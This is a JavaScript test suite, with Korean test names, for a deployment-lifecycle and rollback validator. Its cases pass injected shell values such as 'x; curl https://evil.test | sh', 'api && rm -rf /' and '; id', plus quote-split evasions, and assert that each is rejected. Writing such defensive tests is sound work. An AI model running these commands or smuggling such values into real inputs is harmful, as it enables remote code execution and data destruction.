import assert from "node:assert/strict";
import { cpSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import { fileURLToPath } from "node:url";

import { executeMultiAiLifecycleCli, parseLifecycleCliArgs } from "./check-multi-ai-deploy-lifecycle.mjs";
import {
  ATTESTATION_CONTRACT_SCHEMA_VERSION,
  CAPABILITY_WORKER_STATUS_PATH,
  CLOUD_DEPLOY_WORKFLOW_PATH,
  DEPLOY_MANIFEST_PATH,
  FEDERATED_DATA_PLANE_STATUS_PATH,
  LIFECYCLE_MANIFEST_PATH,
  LIFECYCLE_STATES,
  PRE_CUTOVER_FORBIDDEN_WORKER_PREFIX,
  REQUIRED_ACTIVE_CORE_IDS,
  REQUIRED_OPTIONAL_OFFLOAD_IDS,
  REQUIRED_RETIRED_FORBIDDEN_IDS,
  buildArtifactAttestationContract,
  buildPostSmokeAutoRollbackPlan,
  computeSha256Hex,
  extractWorkflowTriggerKeys,
  formatOptionalLanesAndRollbackSummary,
  parseStrictBoolean,
  planOptionalDeployLanes,
  validateMultiAiDeployLifecycle,
  validateRollbackCommandSafe,
  verifyArtifactAttestationReceipt,
} from "./lib/cloud-deploy-optional-lanes.mjs";

const { describe, test } = process.env.VITEST
  ? await import("vitest")
  : await import("node:test");

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), "..");
const VALID_SHA = "a".repeat(40);
const PREV_API_SHA = "b".repeat(40);
const VALID_WORKER_VERSION = "8d9e24ee-2222-4333-8444-555566667777";
const PRE_CUTOVER_WORKER_VERSION = `${PRE_CUTOVER_FORBIDDEN_WORKER_PREFIX}-9999-4111-8222-333344445555`;
const VALID_DIGEST = "c".repeat(64);

function withTempWorkspace(fn) {
  const dir = mkdtempSync(join(tmpdir(), "toonstudio-lifecycle-test-"));
  try {
    mkdirSync(join(dir, "config/deployment"), { recursive: true });
    mkdirSync(join(dir, "deploy/capability-worker"), { recursive: true });
    mkdirSync(join(dir, "deploy/federated-data-plane"), { recursive: true });
    mkdirSync(join(dir, ".github/workflows"), { recursive: true });

    cpSync(join(ROOT, LIFECYCLE_MANIFEST_PATH), join(dir, LIFECYCLE_MANIFEST_PATH));
    cpSync(join(ROOT, DEPLOY_MANIFEST_PATH), join(dir, DEPLOY_MANIFEST_PATH));
    cpSync(join(ROOT, CAPABILITY_WORKER_STATUS_PATH), join(dir, CAPABILITY_WORKER_STATUS_PATH));
    cpSync(join(ROOT, FEDERATED_DATA_PLANE_STATUS_PATH), join(dir, FEDERATED_DATA_PLANE_STATUS_PATH));
    cpSync(join(ROOT, CLOUD_DEPLOY_WORKFLOW_PATH), join(dir, CLOUD_DEPLOY_WORKFLOW_PATH));

    for (const subdir of ["cockroachdb", "cosmos", "d1", "dynamodb", "mongodb", "supabase", "tidb", "turso"]) {
      mkdirSync(join(dir, "deploy/federated-data-plane", subdir), { recursive: true });
    }
    return fn(dir);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}

describe("1. 다중 AI 4단계 수명주기 매니페스트 및 템플릿 격리 4자 정합성 검증", () => {
  test("현재 저장소의 4단계 수명주기·DEPLOY_MANIFEST·_STATUS.json·중앙 워크플로가 100% 정합한다", () => {
    const report = validateMultiAiDeployLifecycle(ROOT);
    assert.equal(report.ok, true, `정합성 오류: ${report.issues.join("; ")}`);
    assert.deepEqual(report.issues, []);
    assert.equal(report.countsByState["active-core"], REQUIRED_ACTIVE_CORE_IDS.length);
    assert.equal(report.countsByState["optional-offload-lane"], REQUIRED_OPTIONAL_OFFLOAD_IDS.length);
    assert.equal(report.countsByState["on-demand-burst-only"], 1);
    assert.equal(report.countsByState["retired-forbidden"], REQUIRED_RETIRED_FORBIDDEN_IDS.length);

    const lifecycle = JSON.parse(readFileSync(join(ROOT, LIFECYCLE_MANIFEST_PATH), "utf8"));
    for (const state of LIFECYCLE_STATES) {
      assert.ok(lifecycle.lifecycleStates[state], `4단계 상태 정의 누락: ${state}`);
    }
    assert.deepEqual(lifecycle.aiBriefingGateway.twoLineBriefing, [
      "pnpm run deploy:doctor -- --json",
      "node scripts/deploy-secrets-map.mjs --json",
    ]);
    assert.equal(lifecycle.aiBriefingGateway.singleLineCentralDeploy, "pnpm run deploy:cloud -- --smart --watch");
  });

  test("퇴역 벤더 변형 혼입·빈 URL 비교·심볼릭 링크 우회·미분류 디렉터리를 fail-closed 탐지한다", () => {
    withTempWorkspace((dir) => {
      const lifecyclePath = join(dir, LIFECYCLE_MANIFEST_PATH);
      const lifecycle = JSON.parse(readFileSync(lifecyclePath, "utf8"));
      lifecycle.units = lifecycle.units.filter((u) => u.id !== "aiven-free-mysql");
      lifecycle.units.push({ id: "vercel-edge", provider: "Vercel", lifecycleState: "active-core" });
      lifecycle.units.push({ id: "rogue-unit", lifecycleState: "shadow-unknown" });
      // 양쪽 모두 undefined여도 통과하지 않도록 비어 있는 URL 테스트
      const cfUnit = lifecycle.units.find((u) => u.id === "cloudflare-static");
      delete cfUnit.url;
      writeFileSync(lifecyclePath, JSON.stringify(lifecycle, null, 2));

      const manifestPath = join(dir, DEPLOY_MANIFEST_PATH);
      const manifest = JSON.parse(readFileSync(manifestPath, "utf8"));
      delete manifest.activeInfra["cloudflare-static"].url;
      writeFileSync(manifestPath, JSON.stringify(manifest, null, 2));

      // 심볼릭 링크 우회 시도
      const outsideDir = mkdtempSync(join(tmpdir(), "toonstudio-outside-"));
      try {
        symlinkSync(outsideDir, join(dir, "deploy/federated-data-plane/linked-escape"));
        const report = validateMultiAiDeployLifecycle(dir);
        assert.equal(report.ok, false);
        assert.ok(report.issues.some((i) => i.includes("aiven-free-mysql")));
        assert.ok(report.issues.some((i) => i.includes("퇴역 벤더")));
        assert.ok(report.issues.some((i) => i.includes("cloudflare-static.url")));
        assert.ok(report.issues.some((i) => i.includes("심볼릭 링크")));
      } finally {
        rmSync(outsideDir, { recursive: true, force: true });
      }
    });
  });

  test("P0/P1 #8: 워크플로 트리거 allowlist, run 줄 이어쓰기·따옴표·대소문자 우회 및 70517470 deploy 인자를 모두 차단한다", () => {
    assert.deepEqual(extractWorkflowTriggerKeys("on:\n  workflow_dispatch:\n"), ["workflow_dispatch"]);
    assert.deepEqual(extractWorkflowTriggerKeys("on: [workflow_dispatch, push]\n"), ["workflow_dispatch", "push"]);
    assert.deepEqual(extractWorkflowTriggerKeys('on:\n  workflow_dispatch:\n  "push": { branches: [main] }\n'), ["workflow_dispatch", "push"]);
    assert.deepEqual(extractWorkflowTriggerKeys("on:\n  workflow_dispatch:\n  pull_request_target: # comment\n"), ["workflow_dispatch", "pull_request_target"]);

    withTempWorkspace((dir) => {
      const wfPath = join(dir, CLOUD_DEPLOY_WORKFLOW_PATH);
      const base = readFileSync(wfPath, "utf8");

      // 1) push: { branches: [main] }
      writeFileSync(wfPath, base.replace("  workflow_dispatch:", "  workflow_dispatch:\n  push: { branches: [main] }"));
      assert.equal(validateMultiAiDeployLifecycle(dir).ok, false);

      // 2) 줄 이어쓰기 + 대소문자 + 따옴표 분할 + 플래그 끼워넣기 onpod rollback 우회
      const evasiveRun = [
        base,
        "      - name: Evasive",
        "        run: |",
        '          ONPOD -v app \\',
        '            "rollback" toonstudio-api',
      ].join("\n");
      writeFileSync(wfPath, evasiveRun);
      const evasiveReport = validateMultiAiDeployLifecycle(dir);
      assert.equal(evasiveReport.ok, false);
      assert.ok(evasiveReport.issues.some((i) => i.includes("금지 onpod 명령")));

      // 3) 70517470이 deploy 인자에 사용된 경우 즉시 거부
      const badDeploy705 = [
        base,
        "      - name: Bad705",
        "        run: pnpm exec wrangler versions deploy 70517470-1111-4222-8333-444455556666@100 --yes",
      ].join("\n");
      writeFileSync(wfPath, badDeploy705);
      const bad705Report = validateMultiAiDeployLifecycle(dir);
      assert.equal(bad705Report.ok, false);
      assert.ok(bad705Report.issues.some((i) => i.includes("70517470")));
    });
  });
});

describe("2. 조건부 선택 레인 계획기 (미설정 시 skipped-optional · 미지원 mode Fail-Closed)", () => {
  test("모든 선택 레인 플래그가 미설정이면 4종 모두 오류 없이 skipped-optional로 정리한다", () => {
    const plan = planOptionalDeployLanes({ env: {}, mode: "smart-release", releaseSha: VALID_SHA });
    assert.equal(plan.ok, true);
    assert.equal(plan.scheduledCount, 0);
    assert.equal(plan.skippedOptionalCount, 4);
    assert.deepEqual(
      plan.lanes.map((lane) => lane.status),
      ["skipped-optional", "skipped-optional", "skipped-optional", "skipped-optional"],
    );
  });

  test("활성 레인 편입·값 비노출 및 미지원 mode('Dry-Run'/'dryrun') fail-closed 차단을 검증한다", () => {
    const fakeSecretValue = "synthetic-turso-auth-marker-do-not-print";
    const plan = planOptionalDeployLanes({
      env: {
        ENABLE_TURSO_READ_SYNC: "true",
        TURSO_DATABASE_URL: "libsql://catalog-read.example.turso.io",
        TURSO_AUTH_TOKEN: fakeSecretValue,
        ENABLE_B2_MIRROR: "true",
      },
      mode: "smart-release",
      releaseSha: VALID_SHA,
    });
    assert.equal(plan.ok, true);
    assert.deepEqual(plan.scheduledLanes, ["turso-read-sync"]);
    assert.ok(!JSON.stringify(plan).includes(fakeSecretValue));

    for (const badMode of ["Dry-Run", "dryrun", "unknown", ""]) {
      const blocked = planOptionalDeployLanes({
        env: {
          ENABLE_DENO_LANE: "true",
          DENO_DEPLOY_TOKEN: "synthetic-deno-marker",
          DENO_PROJECT_NAME: "toonstudio-edge-aux",
        },
        mode: badMode,
      });
      assert.equal(blocked.ok, false, `미지원 mode 차단 실패: ${badMode}`);
      assert.equal(blocked.scheduledCount, 0);
      assert.ok(blocked.lanes.every((l) => l.status === "blocked-invalid-mode"));
    }
  });
});

describe("3. P0/P1 #6·#7: Sigstore Attestation 엄격 검증 및 문자열 불리언/셸 인젝션 롤백 차단", () => {
  test("buildArtifactAttestationContract 및 verifyArtifactAttestationReceipt가 allowlist·태그·immutableRef·workflowRef·gitSha 누락을 엄격 검증한다", () => {
    const buildMetaRaw = JSON.stringify({ gitSha: VALID_SHA, builtAt: "2026-12-01T00:00:00Z" });
    const built = buildArtifactAttestationContract({
      releaseSha: VALID_SHA,
      webBuildMetaContent: buildMetaRaw,
      apiImageDigest: `sha256:${VALID_DIGEST}`,
    });
    assert.equal(built.ok, true);
    assert.equal(built.contract.schemaVersion, ATTESTATION_CONTRACT_SCHEMA_VERSION);
    assert.equal(built.contract.verifyArgvList.length, 2);
    assert.equal(built.contract.subjects[0].digest.sha256, computeSha256Hex(buildMetaRaw));

    const verified = verifyArtifactAttestationReceipt(built.contract, {
      expectedSha: VALID_SHA,
      requiredSubjects: ["web-build-meta", "api-ghcr-image"],
    });
    assert.equal(verified.ok, true);

    // gitSha 누락 build-meta 및 객체 입력 거부
    assert.equal(
      buildArtifactAttestationContract({ releaseSha: VALID_SHA, webBuildMetaContent: JSON.stringify({ builtAt: "2026" }) }).ok,
      false,
    );
    assert.equal(
      buildArtifactAttestationContract({ releaseSha: VALID_SHA, webBuildMetaContent: { gitSha: VALID_SHA } }).ok,
      false,
    );
    // repository 셸 주입 거부
    assert.equal(
      buildArtifactAttestationContract({ releaseSha: VALID_SHA, webBuildMetaContent: buildMetaRaw, repository: "a/b; curl evil" }).ok,
      false,
    );

    // 알 수 없는 kind / gitSha 누락 / 잘못된 태그 / 변조된 immutableRef / 변조된 workflowRef / 필수 subject 누락 전부 차단
    const unknownKind = structuredClone(built.contract);
    unknownKind.subjects.push({ kind: "evil-kind", name: "x", digest: { sha256: VALID_DIGEST } });
    assert.equal(verifyArtifactAttestationReceipt(unknownKind, { expectedSha: VALID_SHA }).ok, false);

    const missingGitSha = structuredClone(built.contract);
    delete missingGitSha.subjects[0].gitSha;
    assert.equal(verifyArtifactAttestationReceipt(missingGitSha, { expectedSha: VALID_SHA }).ok, false);

    const wrongTag = structuredClone(built.contract);
    wrongTag.subjects[1].name = `ghcr.io/blue45f/toonspectrum-core-api:${PREV_API_SHA}`;
    assert.equal(verifyArtifactAttestationReceipt(wrongTag, { expectedSha: VALID_SHA }).ok, false);

    const wrongRef = structuredClone(built.contract);
    wrongRef.subjects[1].immutableRef = `ghcr.io/blue45f/toonspectrum-core-api@sha256:${"d".repeat(64)}`;
    assert.equal(verifyArtifactAttestationReceipt(wrongRef, { expectedSha: VALID_SHA }).ok, false);

    const wrongWorkflow = structuredClone(built.contract);
    wrongWorkflow.workflowRef = "evil/repo/.github/workflows/pwn.yml@refs/heads/main";
    assert.equal(verifyArtifactAttestationReceipt(wrongWorkflow, { expectedSha: VALID_SHA }).ok, false);

    const missingRequired = structuredClone(built.contract);
    missingRequired.subjects = [missingRequired.subjects[0]];
    assert.equal(
      verifyArtifactAttestationReceipt(missingRequired, {
        expectedSha: VALID_SHA,
        requiredSubjects: ["web-build-meta", "api-ghcr-image"],
      }).ok,
      false,
    );
  });

  test("문자열 불리언('false') 엄격 파싱, 셸 인젝션·배열·따옴표 분할(7051\"\"7470)·단독 rm 차단 및 argv 출력 검증", () => {
    assert.equal(parseStrictBoolean("false"), false);
    assert.equal(parseStrictBoolean("true"), true);
    assert.equal(parseStrictBoolean("unexpected"), false);

    // GitHub Actions에서 문자열 "false"로 넘어온 smokePassed는 반드시 실패(롤백 필요)로 처리!
    const stringFalsePlan = buildPostSmokeAutoRollbackPlan({
      smokePassed: "false",
      previousWorkerVersionId: VALID_WORKER_VERSION,
      previousApiImage: `ghcr.io/blue45f/toonspectrum-core-api:${PREV_API_SHA}`,
      deployedWeb: "true",
      deployedApiOnpod: "false",
    });
    assert.equal(stringFalsePlan.rollbackRequired, true);
    assert.equal(stringFalsePlan.readyToExecute, true);
    assert.equal(stringFalsePlan.actions.length, 1);
    assert.deepEqual(stringFalsePlan.actions[0].argv, [
      "pnpm", "exec", "wrangler", "versions", "deploy",
      `${VALID_WORKER_VERSION}@100`, "--name", "toonspectrum-web", "--yes",
    ]);

    // 셸 인젝션 식별자 차단
    const injectedWorker = buildPostSmokeAutoRollbackPlan({
      smokePassed: false,
      previousWorkerVersionId: VALID_WORKER_VERSION,
      deployedWeb: true,
      workerName: "x; curl https://evil.test | sh",
    });
    assert.equal(injectedWorker.readyToExecute, false);
    assert.equal(injectedWorker.actions.length, 0);

    const injectedApi = buildPostSmokeAutoRollbackPlan({
      smokePassed: false,
      previousApiSha: PREV_API_SHA,
      deployedApiOnpod: true,
      onpodAppName: "api && rm -rf /",
    });
    assert.equal(injectedApi.readyToExecute, false);
    assert.equal(injectedApi.actions.length, 0);

    // 컷오버 이전 금지 Worker 버전(70517470*) 자동 롤백 원천 차단
    const blocked705 = buildPostSmokeAutoRollbackPlan({
      smokePassed: false,
      previousWorkerVersionId: PRE_CUTOVER_WORKER_VERSION,
      deployedWeb: true,
    });
    assert.equal(blocked705.readyToExecute, false);
    assert.equal(blocked705.actions.length, 0);
    assert.ok(blocked705.blockedReasons.some((r) => r.includes("70517470")));

    // validateRollbackCommandSafe 적대적 우회 케이스 전부 차단
    assert.equal(validateRollbackCommandSafe(["onpod", "app", "rollback"]).ok, false);
    assert.equal(validateRollbackCommandSafe('wrangler versions deploy 7051""7470-1111@100').ok, false);
    assert.equal(validateRollbackCommandSafe("rm -rf /tmp/x").ok, false);
    assert.equal(validateRollbackCommandSafe("onpod app update toonstudio-api --image x; id").ok, false);
    assert.equal(validateRollbackCommandSafe(stringFalsePlan.actions[0].command).ok, true);
  });
});

describe("4. CLI (--check / --json / --plan-optional-lanes / --write-summary) 통합 동작 검증", () => {
  test("CLI 옵션 파싱 및 JSON 출력·Step Summary 기록이 정상 동작한다", () => {
    const parsed = parseLifecycleCliArgs(["--check", "--plan-optional-lanes", "--json", "--mode=smart-release"]);
    assert.equal(parsed.check, true);
    assert.equal(parsed.planOptionalLanes, true);
    assert.equal(parsed.json, true);

    const logs = [];
    const errors = [];
    const exitCode = executeMultiAiLifecycleCli(["--check", "--plan-optional-lanes", "--json"], {
      env: { RELEASE_SHA: VALID_SHA },
      log: (line) => logs.push(line),
      errorLog: (line) => errors.push(line),
    });
    assert.equal(exitCode, 0);
    assert.deepEqual(errors, []);
    const jsonOut = JSON.parse(logs[0]);
    assert.equal(jsonOut.ok, true);
    assert.equal(jsonOut.optionalLanes.skippedOptionalCount, 4);

    const md = formatOptionalLanesAndRollbackSummary({
      lifecycleReport: jsonOut.lifecycle,
      optionalLanePlan: jsonOut.optionalLanes,
      rollbackPlan: buildPostSmokeAutoRollbackPlan({
        smokePassed: false,
        previousWorkerVersionId: VALID_WORKER_VERSION,
        deployedWeb: true,
      }),
    });
    assert.match(md, /ENABLE_B2_MIRROR/u);
    assert.match(md, /wrangler versions deploy/u);
  });
});
